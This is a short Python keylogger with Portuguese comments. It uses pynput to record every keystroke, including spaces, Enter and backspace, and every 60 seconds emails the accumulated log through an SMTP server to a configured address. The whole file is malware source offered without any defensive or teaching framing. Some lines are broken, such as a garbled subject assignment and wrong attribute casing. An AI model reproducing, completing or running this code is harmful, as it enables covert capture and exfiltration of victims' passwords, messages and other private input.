from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#CONFIGURAÇÕES DE E-MAIL
EMAIL_ORIGEM = "endereço@email.com"
EMAIL_DESTINO = "endereço@email.com"
SENHA_EMAIL = "senha do email app"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg =['SUBJECT'] = "Dados capturados peo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO
        try:
            server = smtplib.SMTP("smtp.dominio.com", 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)
    
        log = ""

    # Agendar o envo a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.key.space:
            log+=" "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.key.backspace:
            log += "[<]"
        else:
            pass #Ignorar control, shift, etc...

# Inicia o keylogger e o envio automático

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()
    